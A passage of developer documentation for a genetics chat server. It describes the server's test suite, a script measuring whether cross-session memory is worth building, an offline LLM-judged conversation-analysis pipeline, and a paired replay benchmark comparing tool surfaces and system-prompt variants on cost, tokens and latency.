| `test_wrapped.py` | The per-user year-in-review: the `user_wrapped` storage, `GET /chat/v1/chat/wrapped` (null without a row, the latest year otherwise) and `scripts/wrapped.py`, which validates content before storing it |
| `test_cost.py` | Cost estimation and context window lookup |
| `test_prompt_cache.py` | The zero-output cache requests: keep-alive timing, cancellation by the next turn, the stop on a re-send that writes, pre-warm cadence, idle and mismatch drops |
| `test_replay_benchmark.py` | Replay harness: SSE/usage parsing, the discarded pre-answer prose kept with the call it followed, `--capture-thinking` (not requested by default, recorded against the iteration the stream names, falling back to the usage count when it names none), paired ordering, matched-pair analysis, tool_result replay, percentiles, error handling, and the per-call metadata taken from the stream's ordering rather than the `done` chunk — a call is attributed to the iteration whose `usage` chunk preceded it, `run_analysis` carries the sandbox's own clock, and arguments still come from the `done` chunk because `llm_service` rewrites the copy it streams (all over a local stub SSE server); `literature_results` captured for a `search_scientific_literature` call or a `literature_review` subagent task and capped, `LITERATURE_TOOL`/`LITERATURE_SUBAGENT_TOOL`/`LITERATURE_SUBAGENT_SKILL`/`LITERATURE_RESULT_CAP` pinned against `literature_judge`/`settings.mcp_max_result_size`, and `--literature-bearing`/`is_case_literature_bearing` filtering `load_cases` before `--limit` |
| `test_arm_resolution.py` | The benchmark's arm preflight: the `nocode`/`code` defaults; the harness's own arm and code-execution-tool literals pinned against `code_execution_requested` and `resolve_tools`; and the three refusals — an unknown `tool_profile` (rather than silently falling back to the no-code surface), an arm that is not the surface it names (a `code` arm resolved without `run_analysis`, or another arm resolved with it), and two arms whose resolved names are equal — against the two that are deliberately survivable, an endpoint-less server and one arm failing to resolve |
| `test_tool_call_detail.py` | The call listing is complete, in emission order, keeps arguments untruncated, and does not count display prose imitating a tool marker |
| `test_benchmark_counters.py` | The recorded 9c6595ac baseline is exactly what the current code computes on that report, so a before/after delta is never a comparison of two different definitions; a discovery script is counted as opening a turn only when it is the first; re-execution is scoped to the case rather than the turn, which is where a refine follow-up shows up at all; every counter is present at 0 rather than absent, so an arm that did none of something is not confused with a report that never measured it |
| `test_benchmark_scorecard.py` | The scorecard never presents an arm that fell over as cheaper or faster: uncomparable cases are excluded from the totals with a reason, interval-priced cost is marked, an unpriced model is not reported as free, and a rate-limited run is called out before any number is read. For `--markdown`: a script is reproduced whole where the column views elide it, a fence outgrows backticks inside the value it wraps, discarded prose and absent tool results are declared, an uncomparable case still shows why its arm failed, and an unknown `--case` returns the refusal `main()` exits non-zero on. Per-arm output: a one-arm file holds only that arm yet still states the pair's comparability, keeps the question when only the other arm recorded it, refuses an unknown arm, and `main()` writes `FILE.<arm>.md` beside the paired file |
| `test_benchmark_transcript.py` | The side-by-side transcript carries what distinguishes a *wide* arm from a *slow* one (per-call iteration, retry loops, script shapes) and never invents a measurement it lacks — an unattributed call has no iteration, and the final iteration's absent tool phase is not reported as a gap |
| `test_pairwise_judge.py` | Blind pairwise judging (every judge call goes through a fake client — the suite never spends money): the arm cannot reach the prompt (no arm name, no tool trace, only the shared *user* turns as context), both presentation orders are actually used and seeded reproducibly across processes, a position-biased judge scores no wins, a failed call leaves the pair `unresolved` and does not pay for a second call, the exact sign test and the `MIN_DECISIVE_PAIRS` power rule (no p-value **and no win rate** below it, in the printed report *and* in every restricted table in the saved JSON), and the harness's own distortions being visible per arm rather than assumed even-handed: characters the answer-slicing rule discarded (and `dropped_prose_blocks` returning that same text with the call it followed, for the transcript and never for the judge), length measured on the text **as shown** to the judge rather than raw, per-arm truncation and provenance-marker counts, and pairs with an unextracted answer getting their own restricted table instead of scoring as losses |
| `test_doc_blocks.py` | The gate for `scripts/gen-doc-blocks.py`: runs it with `--check`, so a generated block in this document that no longer matches its source fails the suite; a hand edit inside a block is rewritten, and a missing marker is refused (exit 2) rather than skipped |

Run tests:
```bash
pytest
pytest --cov=src/genetics_mcp_server  # with coverage
pytest -n 0                           # single process, for a readable failure
```

The suite runs on two xdist workers by default (`addopts` in `pyproject.toml`). The split is
`--dist loadfile` rather than the default `loadscope` because several files share
process-global state — `rate_limit._requests`, the `get_settings` cache — and are written to
be ordered within a file, so a whole file has to land on one worker. Two rather than `auto`
because each worker holds a full app import: four exhausted a 16 GB host mid-run.

`pytest-randomly` (pinned to 4.1.0 in the `dev` extra) shuffles test order on every run, so
order-dependent state leaking between tests fails visibly instead of hiding behind the
collection order. The seed is printed in the pytest header; reproduce a failure with
`pytest --randomly-seed=<seed>`, or take the collection order out of the picture with
`pytest -p no:randomly`. The pin is deliberate — the seed-to-order mapping is not stable
across plugin versions, so a seed quoted in a bug report only means something at one version.

## Cross-session memory premise measurement

`memory_digest.py` extracts entities from an assistant message's stored `content_json`:
`(kind, value)` pairs over a closed set of kinds — gene, phenotype, variant, dataset,
view. It reads only `tool_use` **inputs**, never tool results — `extract_entities` takes
`tool_results_json` and ignores it, so memory can never be built from fetched rows. The
parameter names it keys on come from `tools/definitions.py`; `query` is resolved per tool,
because it carries a gene for `search_genes` and a sentence for `search_scientific_literature`.
SQL (`query_database.sql`) and script text (`run_analysis.code`) are mined with regexes for
view names, rsids, variant ids and literals compared against a named column. The premise
script additionally calls `extract_marker_entities` (the `[TOOLUSE:<base64>]` display markers
the browser writes into `content` for rows stored before `content_json` existed) and
`extract_user_entities` (rsids and variant ids typed directly into a user message) — both are
what keep the oldest sessions from reading as entity-free; the session digest itself calls
`extract_entities` alone, because every row it reads postdates `content_json`.

`scripts/memory_premise_stats.py` is the gate that decides whether cross-session memory is
worth building. It opens chat_history.db read-only and prints one JSON object: returning-user
share of sessions, the share of returning sessions whose first user message re-mentions an
entity from one of that user's earlier sessions, refer-back phrase share, first-turn tool-arg
overlap, inter-session gap and sessions-per-user distributions, all-time and last 90 days,
plus per-turn cost from `chat_turn_metrics` where that table exists. It emits no user id,
email or session id, because the production run pipes it into a pod over stdin:

```bash
python -m genetics_mcp_server.scripts.memory_premise_stats --bundle > /tmp/premise.py
kubectl -n genetics exec -i deploy/chat-backend -- python - < /tmp/premise.py > out.json
```

`--bundle` inlines `memory_digest.py` above the script and strips the import, because the
deployed image predates that module. Everything the measurement needs therefore has to live
in `memory_digest.py` or be re-stated in the script: `DIGEST_WINDOW_SESSIONS` and `user_hash`
are copies of `memory_gate.MEMORY_PROJECT_SESSION_CAP` and `memory_gate.user_log_hash`, and
a test asserts the pseudonyms agree. Production also predates `chat_turn_metrics`, where the
script reports `"table missing"`; the cost baseline then comes from the BigQuery log sink
instead — `scripts/memory_premise_cost.sql`, run with `bq query --use_legacy_sql=false`.

### Are those sessions one line of work or several?

The `clusters` section answers the question the counts above cannot: whether a user's
history is one project or several, and so whether a memory over *recent* sessions is
carrying the wrong project's context. `memory_digest.cluster_sessions(entity_sets,
min_shared)` groups a user's sessions by single-linkage over the entities they share,
restricted to `STRICT_KINDS` (gene, phenotype, variant) — a `resource` argument makes
`dataset:finngen` an entity of nearly every session, so linking on it would collapse a
history into one cluster. Single linkage chains, so the threshold matters and both are
reported: `min_shared=1` merges two lines of work that touch one gene in common,
`min_shared=2` asks a project to be recognisable by more than one identifier. The function
is a pure mapping of session key → cluster id, numbered from each cluster's smallest key so
the result cannot depend on iteration order; it is written to be reused by the product, not
only by this script.

`analyse_clusters` computes three shares per window and threshold. **M1** is the share of
users with at least `M1_MIN_SESSIONS` in-window sessions that have two or more clusters of
three or more sessions — are users multi-threaded at all. **M2** takes the returning
sessions whose first user message re-mentions a strict entity from an earlier session and
reports the share where the session an unscoped digest would have led with — the newest earlier
session in `recency_key` order, mirroring `get_recent_sessions_for_digest`'s
`updated_at DESC, id DESC` (the accessor's pinned sessions and its NULL-`updated_at` handling are
not reproduced; `recency_key` falls back to `created_at`) — sits in a different cluster from where
that entity was worked on. **M3** shares that denominator and counts the re-mentions whose source session (the most
recent earlier session naming the entity, the one the digest would surface) has fallen out
of the last-`DIGEST_WINDOW_SESSIONS` window while still belonging to the current session's
cluster: the miss a project-scoped memory recovers and a recency-scoped one cannot. A pinned
source session is treated as in-window regardless of recency, matching
`get_recent_sessions_for_digest`, which returns pinned sessions in addition to the recency
window; `collect` reports whether that distinction was even readable, as
`clusters.pinned_visible` — false when `chat_sessions` predates the `pinned_at` column (the
production schema at the time this was written), in which case every pinned source outside
the window is counted as a miss anyway and `m3_window_miss_share` is biased up. The clustering
universe is the window's own sessions, so the last-90-day figures cluster only sessions created in
those 90 days and a line of work older than the window reads as a separate cluster or as none,
biasing M3 down. Most
re-mentions cannot structurally be a window miss, because the user had at most
`DIGEST_WINDOW_SESSIONS` prior in-window sessions at that point and every one of those is
trivially inside the window; `analyse_clusters` also reports `m3_eligible_remention_sessions`
and `m3_window_miss_share_eligible`, restricting the denominator to re-mentions where the
user had more prior in-window sessions than that, which is the share the premise's gate
should read. An entity worked on in earlier sessions of more than one cluster is counted as
evidence for neither M2 nor M3, and those sessions are reported separately as
`remention_sessions_with_ambiguous_entity`.

`cluster_quality` dumps the shapes behind the shares so they can be judged by eye: per user,
cluster sizes and each multi-session cluster's most frequent entities. Users are named by
`user_hash` alone and no session id, address or message text is emitted, on the same rule as
the rest of the output. The kill criterion these numbers feed is the epic's, not this
document's.

## Conversation Analysis

`scripts/analyze_conversations.py` is an offline tool that reads the chat-history
SQLite DB, persists per-conversation analysis results back into that DB (the
`conversation_analysis` / `conversation_issue` tables), and produces a markdown
report (`report.md`) plus an eval dataset. With `--output-dir` it also writes a
local-dev `metrics.json` (consumed by `plot_conversation_scores.py` for
quality-over-time plots).

Its quality judge scores **one conversation at a time, absolutely**, which is the right
instrument for sampling and for tracking quality over time and the wrong one for
comparing two arms' answers to the same question — see *Paired Quality Judging* below,
which is a separate instrument over the replay benchmark's own transcripts and does not
read this DB.

- **Eval export** (`export_eval_dataset()` → `eval_dataset.json`) picks representative
  conversations per topic and, besides the display transcript (`turns`, capped at 2,000
  chars per message), emits `user_turns`: every user turn of the session in order, with
  untruncated content and the options in force at that turn (`verbosity`, `tool_profile`,
  `instruction_set_id`, `literature_backend`). This is what makes a multi-turn replay
  possible — `first_user_message` alone only reproduces the opening. **Each row's own
  values are the options in force at that row, nulls included**: the browser sends all
  four keys on every `saveMessage` and `add_message` stores exactly what the request
  carried, so a null is a recorded choice rather than a gap — `tool_profile IS NULL`
  specifically means "all tools" (`build_anthropic_tools` applies no category filter
  when it is `None`). Carrying the last non-null value forward would export a user who
  switched back to all-tools as still running the previous profile. The one exception
  is a row on which **all four** columns are null, which cannot have been written by
  the current client and so predates the wiring; there the previous turn's settings
  carry forward. Message order uses `message_sort_keys()` — `(created_at, rowid)`,
  because `created_at` has one-second resolution and a user turn routinely shares a
  second with its reply. All previously exported keys are retained.
- **Models** (env-overridable): both topic classification (`$ANALYZE_TOPIC_MODEL`)
  and the quality judge (`$ANALYZE_QUALITY_MODEL`) default to Opus 5.
  CLI flags `--topic-model` / `--quality-model` override the env defaults.
- **Thinking is off** on every analysis call (`thinking_off_kwargs()`): the output is
  a JSON object, so reasoning tokens only add cost and latency. Opus 5 thinks by
  default, so opting out has to be explicit — and Fable/Mythos reject the opt-out,
  hence the model check. Responses are read with `response_text()`, which
  concatenates the `text` blocks instead of indexing `content[0]` — a thinking-capable
  model leads with a `ThinkingBlock` that has no `.text`, which is what broke the
  nightly job when it moved to Opus 5.
- **LLM-as-judge** evaluates each conversation. The judge is given today's date and
  is told it cannot see raw tool output, so it must not flag real (precise, recent)
  data as fabricated. Attachments (stored only in a message's `content_json`) are
  surfaced to the judge so file-based questions aren't mistaken for fabrication.
- **Disposition** classifies each conversation's outcome: `good_answer`,
  `agent_failure`, `technical_failure`, `out_of_scope`, `unfinished`,
  `weird_or_unclear`. Only `good_answer`/`agent_failure` count toward the
  **agent-quality** metric (successful/neutral/unsuccessful). `technical_failure`
  keeps a low score but buckets separately (infra ≠ agent); out-of-scope / unfinished
  / weird requests are not penalized. This keeps the quality trend measuring only
  conversations the agent could have done well at. Conversations the judge skipped
  (no quality score) and with no user rating are labelled `unknown` rather than given
  a heuristic label, so they stay out of the quality metric.
- **`has_error_response`** means a tool result in the session reported a failure, whole
  (`success: false`) or for one item of a batch (`_error`). `load_data` reduces
  `tool_results_json` to that count row by row and never keeps the text, which is what
  holds the job's memory down. Matching the assistant's prose instead flagged every
  answer that mentioned a standard error.
- **Tool-call counting** comes from the `tool_use` blocks in `chat_messages.content_json`,
  which is the real record of what the model called. The `*[Using tool: X]*` markers in
  `content` are display prose — injected for the UI and stripped from replayed history by
  `_strip_tool_use_markers` — so they are only a fallback, used for rows that carry no
  block list at all (history predating the `content_json` migration).
  `parse_tool_calls_from_content_json()` returns `None` for such rows and `[]` for a row
  that was recorded and called nothing, which is what keeps the fallback in
  `message_tool_calls()` targeted instead of silently preferring one source. Malformed
  or non-list `content_json` degrades to `None` rather than raising: the column is
  client-supplied and one bad row must not fail a run over thousands.
- **Counting coverage is reported alongside every tool aggregate.** `build_tool_coverage()`
  returns a per-session provenance frame plus a `ToolCountCoverage` summary (assistant
  messages and tool calls per source, sessions fully covered by `content_json`). A session
  with even one marker-counted assistant message gets
  `ConversationMetrics.tool_count_is_lower_bound`, the report prints a **Counting coverage**
  block under Tool Usage Patterns, and every tool aggregate carries an explicit
  lower-bound caveat when any session is not fully covered; per-session counts render as
  `>=N` wherever the session's flag is set. This exists so a tool-count aggregate is never
  quoted — or benchmarked against — as if it were a total. Note that full coverage is not
  the same as completeness: the browser also persists partial `content_json` when a stream
  is interrupted (`LLMChat`'s `partialMsg` path), so a present block list may be truncated
  at the point the stream died while still counting as fully covered. An empty frame is
  reported as "no assistant messages" rather than exact.
- **Issue categorization**: the judge's detailed per-conversation issues are mapped
  onto a fixed taxonomy (`conversation_prompts.py:ISSUE_CATEGORIES`) via a separate
  cheap pass (batched, on the topic model) so the report surfaces recurring problems
  instead of count-1 unique strings. The judge also returns `nits` (minor blemishes)
  and `strengths`, stored on the metrics as `llm_nits` / `llm_strengths` but never
  categorized, so they cannot inflate the issue chart; anything the categorizer
  files as `not_an_issue` (`NON_ISSUE_CATEGORIES`) is dropped before persistence for
  the same reason. An issue the model did not assign — a failed batch, a skipped id —
  is *not* defaulted and cached: it reads as `other` for that run only and is retried
  on the next. Both batch prompts parse the answer with `extract_json_list`, which
  accepts the requested array *or* one object per line — Opus 5 with thinking off
  usually answers in the latter form, and the old first-value parser then dropped the
  whole batch behind a 200 OK. That, plus the cached fallback, was the August 2026
  "other" spike (half the nights after the 2026-07-25 Opus 5 switch came back 100%
  `other`; a 529 at 02:30 did the same on 2026-09-03). A failed batch also makes the
  run exit non-zero so the CronJob's `OnFailure` restart retries it.
- **Caching**: per-session topic + quality + derived results are persisted to the
  `conversation_analysis` / `conversation_issue` SQLite tables (with the full
  `ConversationMetrics` blob in `metrics_json`) and read back via `get_analysis_map`
  so already-analyzed sessions skip the LLM. A session is treated as cached only if
  its row's `analyzer_version` equals the module-level `ANALYZER_VERSION` (bumping
  that constant invalidates every cached analysis). `source_updated_at` is stored as
  the raw `chat_sessions.updated_at` string so staleness comparisons stay consistent.
  Each row also records the two judge models that produced it (`topic_model`,
  `quality_model`, from `--topic-model` / `--quality-model`) as plain TEXT columns, so
  an aggregate over the quality columns can `GROUP BY` them and see whether it is mixing
  judges. A model is written **only for a field the run actually recomputed**: a session
  replayed from the cache (and `--no-llm`, and a session the judge skipped) passes
  `None`, and the upsert `COALESCE`s it, so the row keeps the model it already had. A
  retained model therefore names the last run that recorded one for that field, which is
  not necessarily the run that produced the value now stored: `--no-llm` still recomputes
  and overwrites the topic by keyword, and `--force` / `--refresh-quality` can null a
  score on a judge API error, in both cases leaving the older model in place. That is
  inherent — `COALESCE` cannot express "clear this". Without that the nightly job — which has no date bounds, so every
  session is in range — would restamp every pre-existing row with the current run's
  model and erase the very mix these columns exist to expose. They are recorded only —
  the model is deliberately **not** part of the staleness predicate, so changing it does
  not trigger an unattended full re-judge. A NULL model means the row was judged before
  the columns existed; which model produced it is not recoverable.
- **Staleness-based selection**: the nightly run does minimal LLM work by asking the DB
  (`get_stale_or_missing_session_ids`) which in-range sessions actually need (re)analysis —
  ones with no row, a continued conversation (`chat_sessions.updated_at` advanced past
  `conversation_analysis.analyzed_at`), or an `analyzer_version` mismatch. Only those are
  evicted from the reconstructed topic/quality cache and sent to the LLM; unchanged,
  current-version sessions are skipped but still flow into the report (the report always
  aggregates the full in-range set, cached + freshly judged). `--start-from` / `--until`
  intersect with the stale set as an additional date filter. Because `upsert_analysis`
  writes `analyzed_at = CURRENT_TIMESTAMP`, a re-judged continued conversation is no
  longer stale on the next run (a future `updated_at` would correctly stay stale).
  After changing the judge prompt or scoring, re-run with `--refresh-quality`
  (re-judge, keep topic cache), `--no-cache` (recompute all), or `--force` (reanalyze
  every conversation from scratch — a superset of `--no-cache` for the selected range;
  `--force` wins over `--refresh-quality` since it recomputes topics too). The issue text →
  taxonomy-category map remains a small sidecar at `<output-dir>/.cache/issue_categories.json`,
  written as `{"taxonomy": <fingerprint of ISSUE_CATEGORIES>, "categories": {...}}`. The
  sidecar is keyed only by issue text, so it is discarded wholesale when the fingerprint
  does not match (or the file is in the older flat format): changing a category name or
  description re-categorizes every issue on the next run with no manual wipe.
- **API retries**: every Anthropic call goes through `create_with_backoff`, which on
  408/409/429/5xx/529 sleeps 15→240 s across five retries on top of the SDK's own two
  sub-second ones. The nightly run has hit multi-minute 529 "overloaded" windows that
  the SDK retries alone did not outlast.

## Replay Benchmark

`scripts/replay_benchmark.py` replays the `user_turns` sequences from
`eval_dataset.json` through `POST /chat/v1/chat` under two arms and
reports per-arm distributions. It is the measurement gate for the code-execution
epic (`genetics-results-suite-4h6`): a candidate arm has to beat the recorded
baseline before it is defaulted on.

**Running it costs real money** — production averaged $2.01 per turn, and the
harness issues two arms per case. `--base-url` therefore defaults to
`http://localhost:8000`, never a deployment, and `--dry-run` resolves the whole plan
(case order, arm order, turn count) without issuing a single request.

- **An arm is a surface on a server.** The spec is `[LABEL=]PROFILE[@URL]`; with no
  `@URL` the arm runs against `--base-url`, which is every single-server run and reports
  exactly as it always did. `--arm-a` defaults to `nocode` and `--arm-b` to `code`, the two
  wire values that straddle the surface split; `--arm-a all` still spells
  `tool_profile: null`, which resolves to the same surface as `nocode`. The preflight asks
  **each arm's own server** what that arm resolved to before anything is spent, and refuses
  four shapes, each of which otherwise produces a plausible report about something else: an
  arm the server reports `known_profile: false` for; an arm that is not the surface it
  names — the `code` arm resolving *without* `run_analysis`, which is what a chat service
  running with `SANDBOX_ENABLED=false` serves, or any other arm resolving *with* it, which
  is a server predating the collapse; two arms **on one server** whose resolved name sets
  are equal; and two arms **on different servers** whose resolved `prompt_variant` is the
  same. An arm the server did not resolve at all (transport error, non-200, or a 200
  carrying no names) is survivable rather than fatal, but both the `run_analysis` check and
  the identical-surface check are skipped for it, and the harness warns saying so. A server
  too old to report `prompt_variant` is likewise a warning: unprovable is not the same as
  equal, and refusing would mean refusing to work with any build that predates the field.
- **The prompt-variant dimension.** To compare two SYSTEM PROMPTS rather than two tool
  surfaces, point the arms at two processes of the same build that differ only in
  `PROMPT_VARIANT` (`config/defaults.py` `PROMPT_VARIANTS`; see § Prompt variants):

      --arm-a 'legacy=code@http://localhost:8000' \
      --arm-b 'condensed=code@http://localhost:8001'

  Identical tool sets are then the point rather than a fault, which is why the
  identical-surface guard applies only within one server. What must differ is the variant,
  and the harness reads that back off `/chat/v1/tools/resolved` rather than trusting what
  the command line asked for — `PROMPT_VARIANT` coerces an unknown name to the default, so
  a typo on one process leaves both arms on the default prompt, which is the identical-
  surface failure wearing different clothes. Two arms that differ in *both* variant and
  resolved tools are allowed and warned about: it is a legitimate thing to measure, but a
  difference in the results cannot be attributed to the prompt alone. The report's `config`
  carries each arm's label, profile, base URL and resolved variant, so a saved run says
  what it compared.
- **Single-arm mode.** `--arm-b none` runs arm A alone. It exists because the counters that
  decide a prompt or image change are per-arm, and paying for a second arm that has not
  changed buys nothing. What it gives up is everything the pairing defends: a model swap or
  a slowdown mid-run lands entirely on the one arm and is indistinguishable from the change
  under test, and `pairwise_judge` has no opposite answer, so **quality is not measured at
  all**. `benchmark_scorecard` is a side-by-side instrument and refuses a one-arm report
  rather than rendering half of one; `benchmark_counters.py` is the per-arm reading —
  iterations, calls, what the scripts contained, wall clock — against a recorded baseline.
  Use single-arm to see whether a change moved the mechanics; use the paired run to decide a
  rollout. `run_benchmark_code.sh` is the code-profile-only wrapper.
  `benchmark_scorecard --markdown` renders a one-arm report too — it is the only
  human-readable output such a run has — but writes ONE file rather than the usual
  paired-plus-per-arm set, since the per-arm view would be the same document under a
  second name. The comparison TABLE still refuses: it is the rollout instrument and has
  nothing to say about one arm. Failed turns in a one-arm file are reported as
  `TURNS FAILED` rather than `NOT COMPARABLE`, because there is no partner whose
  failure could have spoiled a comparison.
- **Running it fast.** With one arm there is no pairing to preserve, so `--concurrency`
  is free to rise to whatever Anthropic and the local stack will take. Two settings on
  the stack are the binding constraint, and neither is a benchmark flag:
  `RATE_LIMIT_PER_HOUR`/`RATE_LIMIT_PER_DAY`/`RATE_LIMIT_PER_WEEK` (chat-backend's own
  limiter, 20/40/100 by default — a 50-turn run trips it and the harness treats that 429 as
  run-invalidating),
  and `ANTHROPIC_RETRY_RATE_LIMIT=true`, which makes chat-backend wait out an Anthropic
  429 rather than failing the turn. That is push-until-refused-then-back-off, not
  header-driven pacing: nothing reads the `anthropic-ratelimit-*` headers to self-throttle
  ahead of a refusal.
  **Concurrency invalidates the wall-clock comparison and nothing else.** Run 9c6595ac was
  serial; every counter except wall clock is concurrency-invariant, while wall clock sums
  per-turn latency and a concurrent run queues against the same local stack.
  `benchmark_counters` prints the warning when the two runs disagree.
- **Paired design.** Both arms of a case run back to back inside one worker, so a
  model swap or an API slowdown mid-run hits both arms equally. `--concurrency`
  parallelises over *cases*; the semaphore is held for the whole case, so the two
  arms of one case never overlap. Case order is deterministic (sorted on
  `session_id`) and the arm order alternates by case index — even cases run
  (A, B), odd cases (B, A) — so the second-position warm-cache advantage does not
  accrue to one arm. The order actually used is recorded per case in the report.
- **The analysis is matched, because the design is paired.** The headline
  distributions (`report["matched"]`) cover only the `(case_id, turn_index)` pairs
  that came back `ok` on *both* arms. Summarising each arm's own `ok` turns
  independently would reward an arm for failing: `replay_case_arm` aborts only the
  failing arm, so an arm that dies on the hard, late, expensive turns keeps just its
  cheap early ones while the healthy arm carries the full tail, and its
  iterations/cost/latency medians drop *because it failed*. The per-arm marginals are
  still reported (`report["per_arm"]`) but printed under an explicit "UNMATCHED
  MARGINALS — not comparable across arms" heading, and the summary states how many
  `ok` turns each arm contributed that the other arm did not.
- **Replayed history carries the tool results.** The `done` chunk's `tool_results`
  are appended after the assistant message as `{"role": "user", "content":
  tool_results}` — exactly what the browser does (`LLMChat.tsx`) and what
  `llm_service` itself does inside the agentic loop. Without them
  `_sanitize_tool_blocks` strips every `tool_use` block of the replayed assistant
  turn as orphaned, so from turn 2 on the model would see an assistant that answered
  out of thin air. That matters more here than anywhere else: tool results are the
  bulk of the context growth the benchmark exists to measure (median 39k → 117k
  tokens across a conversation), and the loss is asymmetric — the arm calling more or
  larger tools loses more context, compressing the measured gap between arms.
- **Metrics come off the SSE stream, not the database.** Every request carries
  `secret=true` (a benchmark must not write into a user's history), and secret chat
  deliberately writes no `chat_turn_metrics` row, so the DB is not an option — see
  the `chat_turn_metrics` section. `llm_service` yields a `usage` chunk per model
  roundtrip; the harness reads `iteration`, per-iteration `input_tokens`,
  `cache_read`, `cache_create`, `output_tokens`, `total_input_tokens`,
  `total_output_tokens`, `context_percent`, `turn_elapsed_ms` and `model_ms` from it,
  and takes the tool-call count from the `done` chunk's `message_content` by counting
  real `tool_use` blocks (never the `*[Using tool: …]*` display markers, which the
  model has been observed to imitate as prose).
- **`literature_results` is the one exception to "results are not recorded".** Every other
  tool call is kept as calls-only (`extract_tool_calls`) — arguments, not the (potentially
  huge) `tool_result` payload. A literature call is the single named exception — a
  `search_scientific_literature` call, or a `launch_subagents` call with a
  `literature_review` task, matching `literature_judge.literature_tool_uses`'s definition
  exactly so the two modules cannot disagree about what counts: each turn's literature
  calls are matched to their `tool_result` by `tool_use_id` and kept as
  `{name, input, content}`, content capped at `LITERATURE_RESULT_CAP` (mirrors
  `settings.mcp_max_result_size`, the size `llm_service` already truncates a tool result to
  server-side; the cap here only bounds report size, since the model never saw more than
  that either), because `literature_judge.py` has to read the answer beside the record the
  model saw to tell a paper's finding from a Perplexity summary sentence or the model's own
  memory. A missing result is recorded as `""`, matching `literature_judge.literature_results()`.
  `--literature-bearing` restricts `load_cases` to cases that called that tool or launched a
  `literature_review` subagent (`is_case_literature_bearing`), applied before `--limit`: the
  default per-topic top/bottom-by-score sample in `eval_dataset.json` is not that population.
  `analyze_conversations.py --literature-bearing` applies the same restriction at export
  time, before its own per-topic sample is taken, and tags every exported case with a
  `literature_bearing` bool (`session_is_literature_bearing`) that `load_cases` prefers over
  re-deriving the answer from `tools_used`, which cannot see a `launch_subagents` call's
  task skill. `--max-per-topic N` sets that per-topic cap explicitly (`0` = no cap); with
  `--literature-bearing` and no explicit `--max-per-topic`, the cap defaults to none, since
  the literature premise is about the whole restricted population, not a per-topic sample of
  it — the nightly default path (neither flag given) still caps at 5. `literature_judge.py
  --report` reads the harness's own `--output` JSON directly — it recognises the shape by the
  `status` field and skips turns that are not `"ok"`, so no separate export step exists for
  it; that shape carries no `earlier_results` field per turn (unlike a prod row), so the
  loader rebuilds it from each turn's own `case_id`/`arm`/`turn_index`, the same
  per-(case, arm) accumulation `build_turns` does per session. The loader also keeps each
  harness turn's `arm` on the turn, so `--report` additionally splits the printed and saved
  summary per arm (`summarize_by_arm`, the same `summarize` arithmetic per arm) before
  printing the pooled figures; `--db` never splits, since prod turns carry no arm.
- **The prose the answer-slicing rule discards is recorded too, with its position.** Every
  turn keeps `final_answer_dropped_prose` — `{after_call, text}` per block — alongside the
  `final_answer_dropped_chars` count, from the same boundary (`dropped_prose_blocks`, beside
  `final_answer_split`, so the two cannot disagree about what was dropped). Always captured,
  no flag: it is the model's own **visible** output, it is small next to the tool arguments
  already in the report, and without it the transcript could only apologise for a missing
  table while presenting the remainder as the whole reply. It is for the reader alone — the
  judge is still shown `final_answer` only, since this half is running commentary about
  tools and scripts and names the arm on sight.
- **`--capture-thinking` records the model's reasoning, and nothing else changes.** Off by
  default. When set, the request carries `capture_thinking: true`, `llm_service` emits a
  `thinking_summary` chunk per reasoning iteration, and each turn keeps them in
  `thinking_detail` (`{iteration, text}`) for `benchmark_scorecard --markdown` to show
  beside the calls they produced. It is a run-level flag rather than a per-turn option
  because it changes what the stream carries, not what the model is asked — no metric moves
  either way, since thinking tokens are already inside `output_tokens` and are billed
  whether or not the summary is returned. The cost is report size, which is why it is opt-in.
  What is recorded is the **summary**: `display: "summarized"` is what the deployment asks
  for, and the raw chain of thought is exposed by no model. The judge is never shown it —
  reasoning names tools and scripts outright, and would identify the arm at once. A server
  that predates the field ignores it and the run records nothing rather than failing.
- **The `usage` chunk's `input_tokens` is the whole context**, i.e.
  `input_tokens + cache_read + cache_creation`, while `total_input_tokens`
  accumulates only the billed uncached input. `cached_input_tokens` is therefore
  derived as `sum(per-iteration input_tokens) - total_input_tokens`.
- **Cost is exact when the stream carries the cache split, and an interval when it
  does not — and the report says which.** Cache reads and cache creations are priced
  far apart, so the sum alone can only be bracketed. Since
  `genetics-results-suite-n3p` the `usage` payload reports `cache_read` and
  `cache_create` separately, and the harness prices the three token classes
  separately into `cost_usd` (`cost_basis: "exact"`). `cost_usd_min` / `cost_usd_max`
  are still computed as the fallback bracket and as a sanity range the exact figure
  must sit inside. A turn is priced exactly only when **every** one of its `usage`
  chunks carried the split; one chunk without it demotes the whole turn to
  `cost_basis: "interval"` with `cost_usd = null`, because a turn priced exactly in
  part and by assumption in the rest is a mixed number wearing an exact label. The
  per-arm summary counts turns by basis and the printed footer states how many turns
  are exact and how many only bracketed, so a mixed run cannot be read as if
  `cost_usd` covered all of it. Pricing also needs a model name the pricing table
  actually knows: without `--model`, *or* with a model `cost.has_pricing()` cannot
  match (`gpt-4o`, a transposed `claude-4-opus`), the USD fields are `null`
  ("not priced", `cost_basis: "unpriced"`) with a warning, not `0` and not silently
  priced at the `_match_pricing` Sonnet fallback.
- **Per-iteration timing localises a slow turn.** `ms_to_first_token` and
  `ms_to_done` are per *turn* and cannot say which roundtrip was slow, which matters
  because context roughly triples between iteration 1 and 7+. The `usage` chunk
  therefore carries two timings, each named for its epoch:
  `turn_elapsed_ms` is **cumulative from the start of the turn** (the same monotonic
  zero as `chat_turn_metrics.wall_ms`), sampled when that iteration's model response
  completed; `model_ms` is that iteration's model call, retry backoff and SSE
  delivery included — it is deliberately *not* labelled model latency, and
  `model_attempts` rides beside it so a retry-inflated reading is identifiable.
  Everything else is derived rather than guessed:
  - `segment_ms` is the difference between consecutive `turn_elapsed_ms` (first
    iteration measured from 0). It is named for its **epoch**, not for an iteration,
    because it is not one: it is `model_ms[N]` plus the tool phase of `N-1`.
  - `pre_model_ms` is `segment_ms - model_ms` — the turn's setup for iteration 1 and
    the *previous* iteration's tool phase thereafter, since the chunk is emitted
    before any tool of its own iteration runs.
  - `tool_phase_ms` re-attributes that span to the iteration whose tools it was
    (`null` on the last iteration, which answered). On the `max_tokens`
    *continuation* path the same span is continuation bookkeeping rather than tool
    time; read it as "what happened between the two model calls".
  - `iteration_ms` is that iteration's own **roundtrip**, `model_ms[N] +
    tool_phase_ms[N]`, so the printed row sums and `slowest_iteration` names the
    roundtrip a reader should go and look at. Deriving it from `segment_ms` (as it
    was before) charged iteration N with iteration N-1's tools — already printed on
    row N-1 — and named the bottleneck one roundtrip too late, which is precisely the
    localisation the field exists to provide. It is `null` whenever either half is
    unmeasured, rather than topping up an unobserved tool phase with `0`.
